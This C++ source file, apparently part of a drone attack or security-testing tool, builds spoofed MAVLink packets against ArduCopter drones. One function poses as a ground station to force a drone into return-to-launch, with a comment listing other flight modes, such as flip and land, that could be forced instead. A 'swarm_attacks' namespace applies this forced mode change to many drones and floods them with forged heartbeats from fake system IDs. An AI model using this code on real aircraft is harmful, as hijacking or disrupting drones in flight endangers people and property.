#include "attack_packets.h"
#include <common/mavlink.h>
std::vector<uint8_t> CreateForcedReturnHomePacket(uint8_t target_system) {
    mavlink_message_t msg;
    uint8_t system_id = 255;   // Attacker (spoofed GCS)
    uint8_t component_id = 0;  // Target component ID (0 = autopilot)

    // Set base_mode to indicate a custom mode change is requested
    uint8_t base_mode   = MAV_MODE_FLAG_CUSTOM_MODE_ENABLED;
    uint32_t custom_mode = 6; // RTL mode in ArduCopter firmware
    // Can add any other mode
    /*  STABILIZE =     0,  // manual airframe angle with manual throttle
        ACRO =          1,  // manual body-frame angular rate with manual throttle
        ALT_HOLD =      2,  // manual airframe angle with automatic throttle
        AUTO =          3,  // fully automatic waypoint control using mission commands
        GUIDED =        4,  // fully automatic fly to coordinate or fly at velocity/direction using GCS immediate commands
        LOITER =        5,  // automatic horizontal acceleration with automatic throttle
        RTL =           6,  // automatic return to launching point
        CIRCLE =        7,  // automatic circular flight with automatic throttle
        LAND =          9,  // automatic landing with horizontal position control
        DRIFT =        11,  // semi-autonomous position, yaw and throttle control
        SPORT =        13,  // manual earth-frame angular rate control with manual throttle
        FLIP =         14,  // automatically flip the vehicle on the roll axis
        AUTOTUNE =     15,  // automatically tune the vehicle's roll and pitch gains
        POSHOLD =      16,  // automatic position hold with manual override, with automatic throttle
        BRAKE =        17,  // full-brake using inertial/GPS system, no pilot input
        THROW =        18,  // throw to launch mode using inertial/GPS system, no pilot input
        AVOID_ADSB =   19,  // automatic avoidance of obstacles in the macro scale - e.g. full-sized aircraft
        GUIDED_NOGPS = 20,  // guided mode but only accepts attitude and altitude
        SMART_RTL =    21,  // SMART_RTL returns to home by retracing its steps
        FLOWHOLD  =    22,  // FLOWHOLD holds position with optical flow without rangefinder
        FOLLOW    =    23,  // follow attempts to follow another vehicle or ground station
        ZIGZAG    =    24,  // ZIGZAG mode is able to fly in a zigzag manner with predefined point A and point B
        SYSTEMID  =    25,  // System ID mode produces automated system identification signals in the controllers
        AUTOROTATE =   26,  // Autonomous autorotation
        AUTO_RTL =     27,  // Auto RTL, this is not a true mode, AUTO will report as this mode if entered to perform a DO_LAND_START Landing sequence
        TURTLE =       28,  // Flip over after crash
        */

    // Populate MAVLink SET_MODE message
    mavlink_set_mode_t set_mode = {};
    set_mode.target_system = target_system; // The drone to send the command to
    set_mode.base_mode = base_mode;         // Mode flags
    set_mode.custom_mode = custom_mode;     // Custom mode value (RTL)

    // Encode the message into MAVLink format
    mavlink_msg_set_mode_encode(system_id, component_id, &msg, &set_mode);

    // Serialize the MAVLink message into a raw byte buffer
    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);

    // Return as a byte vector ready to be sent over a communication channel
    return std::vector<uint8_t>(buffer, buffer + len);
}

std::vector<uint8_t> CreateHeartbeatPacket(uint8_t system_id) {
    mavlink_message_t msg;
    uint8_t component_id = 0;  // Typically 0 for autopilot

    mavlink_heartbeat_t heartbeat = {};
    heartbeat.type = MAV_TYPE_QUADROTOR;
    heartbeat.autopilot = MAV_AUTOPILOT_ARDUPILOTMEGA;
    heartbeat.base_mode = 0;
    heartbeat.custom_mode = 0;
    heartbeat.system_status = MAV_STATE_ACTIVE;

    mavlink_msg_heartbeat_encode(system_id, component_id, &msg, &heartbeat);

    uint8_t buffer[MAVLINK_MAX_PACKET_LEN];
    uint16_t len = mavlink_msg_to_send_buffer(buffer, &msg);

    return std::vector<uint8_t>(buffer, buffer + len);
}
namespace swarm_attacks {
std::vector<Emission> ForceRTL(const std::vector<uint32_t>& targets) {
    std::vector<Emission> out;
    for (uint32_t target : targets)
        out.push_back({target, static_cast<uint16_t>(5549 + target), CreateForcedReturnHomePacket(target)});
    return out;
}
std::vector<Emission> HeartbeatFlood(uint32_t drones) {
    std::vector<Emission> out;
    for (uint8_t id = 4; id <= 20; ++id) {
        auto bytes = CreateHeartbeatPacket(id);
        for (uint32_t target = 1; target <= drones; ++target)
            out.push_back({target, 20000, bytes});
    }
    return out;
}
}
